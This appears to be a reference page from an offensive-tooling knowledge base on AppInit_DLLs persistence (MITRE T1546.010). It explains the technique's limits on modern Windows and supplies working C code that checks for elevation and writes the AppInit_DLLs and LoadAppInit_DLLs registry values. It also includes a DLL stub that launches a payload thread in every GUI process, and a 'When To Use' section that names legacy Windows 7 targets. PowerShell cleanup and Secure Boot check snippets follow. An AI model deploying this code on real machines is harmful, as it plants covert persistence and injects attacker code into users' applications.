# AppInit_DLLs Persistence

## ⚠️ IMPORTANT LIMITATIONS

**This technique is heavily restricted on modern Windows (8+):**

1. **Secure Boot enabled** → AppInit_DLLs mechanism is completely **disabled**. DLLs will not load even if registry values are set.
2. **Even without Secure Boot** → `RequireSignedAppInit_DLLs` enforces code signing. Unsigned/untrusted DLLs will not load.

**Practical verdict**: This technique is largely non-functional on modern systems with default security settings. Include only as a reference or when targeting legacy/misconfigured systems.

## Overview

AppInit_DLLs causes specified DLLs to be injected into every GUI process that loads `user32.dll` (which is most user-mode GUI applications).

- **MITRE ATT&CK**: T1546.010
- **Privilege**: Administrator (HKLM write required)
- **Trigger**: Any GUI process loading user32.dll (on legacy systems)
- **Registry path**: `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows`

## Registry Values

| Value Name | Type | Purpose |
|-----------|------|---------|
| `AppInit_DLLs` | REG_SZ | Space/comma-separated DLL paths |
| `LoadAppInit_DLLs` | REG_DWORD | Must be 1 to enable loading |
| `RequireSignedAppInit_DLLs` | REG_DWORD | If 1, only signed DLLs load |

## C Implementation

```c
#include <Windows.h>
#include <strsafe.h>
#include <stdio.h>

#pragma comment(lib, "Advapi32.lib")

#define APPINIT_PATH        L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows"
#define APPINIT_DLLS_VALUE  L"AppInit_DLLs"
#define LOAD_APPINIT_VALUE  L"LoadAppInit_DLLs"
#define MAX_DLL_PATH        4096

static BOOL IsProcessElevated(void) {
    HANDLE hToken = NULL;
    TOKEN_ELEVATION Elevation = { 0 };
    DWORD dwLen = 0;
    BOOL bElevated = FALSE;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
    GetTokenInformation(hToken, TokenElevation, &Elevation, sizeof(TOKEN_ELEVATION), &dwLen);
    bElevated = Elevation.TokenIsElevated;
    if (hToken) CloseHandle(hToken);
    return bElevated;
}

BOOL SetAppInitDlls(IN LPCWSTR pszDllPath) {
    HKEY    hKey            = NULL;
    DWORD   dwLoadAppInit   = 0;
    DWORD   dwEnabled       = 1;
    DWORD   dwDataLen       = sizeof(DWORD);
    WCHAR   szCurrentDlls[MAX_DLL_PATH] = { 0 };
    WCHAR   szNewDlls[MAX_DLL_PATH]     = { 0 };
    LSTATUS STATUS          = ERROR_SUCCESS;

    printf("[!] AppInit_DLLs Warning: Blocked by Secure Boot and RequireSignedAppInit_DLLs on modern Windows\n\n");

    if (!IsProcessElevated()) {
        printf("[!] AppInit_DLLs requires Administrator privileges\n");
        return FALSE;
    }

    STATUS = RegOpenKeyExW(HKEY_LOCAL_MACHINE, APPINIT_PATH, 0, KEY_QUERY_VALUE | KEY_SET_VALUE, &hKey);
    if (STATUS != ERROR_SUCCESS) {
        printf("[!] RegOpenKeyExW Failed: 0x%08X\n", STATUS);
        return FALSE;
    }

    // Read current LoadAppInit_DLLs
    RegQueryValueExW(hKey, LOAD_APPINIT_VALUE, NULL, NULL, (PBYTE)&dwLoadAppInit, &dwDataLen);
    printf("[i] LoadAppInit_DLLs = %lu\n", dwLoadAppInit);

    // Read current AppInit_DLLs
    dwDataLen = MAX_DLL_PATH * sizeof(WCHAR);
    RegQueryValueExW(hKey, APPINIT_DLLS_VALUE, NULL, NULL, (PBYTE)szCurrentDlls, &dwDataLen);
    printf("[i] Current AppInit_DLLs: \"%ws\"\n", szCurrentDlls);

    // Build new value (append if not already present)
    if (lstrlenW(szCurrentDlls) == 0) {
        StringCchCopyW(szNewDlls, MAX_DLL_PATH, pszDllPath);
    } else {
        StringCchPrintfW(szNewDlls, MAX_DLL_PATH, L"%s %s", szCurrentDlls, pszDllPath);
    }

    printf("[i] New AppInit_DLLs: \"%ws\"\n", szNewDlls);

    // Enable LoadAppInit_DLLs if not already enabled
    if (dwLoadAppInit != 1) {
        RegSetValueExW(hKey, LOAD_APPINIT_VALUE, 0, REG_DWORD, (PBYTE)&dwEnabled, sizeof(DWORD));
        printf("[+] LoadAppInit_DLLs enabled\n");
    }

    // Set AppInit_DLLs
    dwDataLen = (lstrlenW(szNewDlls) + 1) * sizeof(WCHAR);
    STATUS = RegSetValueExW(hKey, APPINIT_DLLS_VALUE, 0, REG_SZ, (PBYTE)szNewDlls, dwDataLen);
    if (STATUS == ERROR_SUCCESS)
        printf("[+] AppInit_DLLs set successfully\n");

    RegCloseKey(hKey);
    return (STATUS == ERROR_SUCCESS);
}
```

## DLL Requirements

For AppInit_DLLs to work on Windows 8+ (if Secure Boot is disabled):
- The DLL **must be signed** (if `RequireSignedAppInit_DLLs` = 1)
- Use `DllMain` as the entry point with `DLL_PROCESS_ATTACH`
- The DLL must not crash or block — it's injected into all GUI processes

```c
// Minimal DLL for AppInit injection
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        // Run payload here — keep it fast and non-blocking
        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)PayloadThread, NULL, 0, NULL);
    }
    return TRUE;
}
```

## Cleanup

```powershell
# Clear AppInit_DLLs and disable loading
$path = "HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Windows"
Set-ItemProperty -Path $path -Name "AppInit_DLLs" -Value ""
Set-ItemProperty -Path $path -Name "LoadAppInit_DLLs" -Value 0
```

## Check If Secure Boot Is Enabled

```powershell
Confirm-SecureBootUEFI
# Returns True if Secure Boot is enabled (AppInit_DLLs will be blocked)
```

## When To Use

- Legacy Windows 7 targets (no Secure Boot)
- Lab environments with Secure Boot disabled and unsigned DLLs allowed
- Demonstration/research purposes only on modern systems
